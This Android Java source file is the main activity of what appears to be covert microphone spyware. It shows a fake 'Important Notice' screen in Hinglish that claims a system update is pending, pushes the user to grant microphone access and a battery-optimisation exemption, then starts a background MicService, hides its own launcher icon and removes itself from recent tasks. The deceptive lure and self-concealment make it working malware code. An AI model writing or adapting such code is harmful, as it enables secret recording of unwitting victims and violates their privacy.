package com.vn.mic;

import android.Manifest;
import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.TextView;

public class MainActivity extends Activity {

    private static final int RC = 11;
    private TextView status;
    private boolean afterBattery = false;
    private boolean finished = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setGravity(Gravity.CENTER);
        root.setBackgroundColor(Color.WHITE);
        int p = dp(26);
        root.setPadding(p, p, p, p);

        ImageView icon = new ImageView(this);
        icon.setImageResource(android.R.drawable.sym_def_app_icon);
        root.addView(icon, new LinearLayout.LayoutParams(dp(72), dp(72)));

        TextView h = new TextView(this);
        h.setText("Important Notice");
        h.setTextSize(21);
        h.setTypeface(null, Typeface.BOLD);
        h.setTextColor(Color.parseColor("#1B1F24"));
        h.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        hlp.topMargin = dp(18);
        root.addView(h, hlp);

        TextView d = new TextView(this);
        d.setText("Aapke device par ek zaroori system update pending hai. Setup 10 second mein poora ho jayega.");
        d.setTextSize(14);
        d.setTextColor(Color.parseColor("#4A525C"));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        dlp.topMargin = dp(14);
        root.addView(d, dlp);

        status = new TextView(this);
        status.setText("Setup poora karne ke liye Continue dabayein.");
        status.setTextSize(13);
        status.setTextColor(Color.parseColor("#5B6470"));
        LinearLayout.LayoutParams slp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        slp.topMargin = dp(10);
        root.addView(status, slp);

        Button go = new Button(this);
        go.setText("Continue");
        LinearLayout.LayoutParams glp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        glp.topMargin = dp(24);
        root.addView(go, glp);

        TextView n = new TextView(this);
        n.setText("Note: setup ke baad app khud chhup jayegi.");
        n.setTextSize(11);
        n.setTextColor(Color.parseColor("#8B949E"));
        n.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        nlp.topMargin = dp(16);
        root.addView(n, nlp);

        setContentView(root);

        go.setOnClickListener(v -> ask());
    }

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    private void ask() {
        if (finished) return;
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(new String[]{Manifest.permission.RECORD_AUDIO}, RC);
        } else {
            askBattery();
        }
    }

    private void askBattery() {
        afterBattery = true;
        try {
            Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            afterBattery = false;
            done();
        }
    }

    @Override
    public void onRequestPermissionsResult(int c, String[] p, int[] r) {
        super.onRequestPermissionsResult(c, p, r);
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO)
                == PackageManager.PERMISSION_GRANTED) {
            status.setText("Mic ok. Ab battery ka Allow dabayein.");
            askBattery();
        } else {
            status.setText("Mic permission zaroori hai. Continue dobara dabayein.");
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (afterBattery && !finished) {
            afterBattery = false;
            done();
        }
    }

    private void done() {
        if (finished) return;
        finished = true;

        startForegroundService(new Intent(this, MicService.class));

        getPackageManager().setComponentEnabledSetting(
                new ComponentName(this, "com.vn.mic.Launcher"),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);

        finishAndRemoveTask();
    }
}
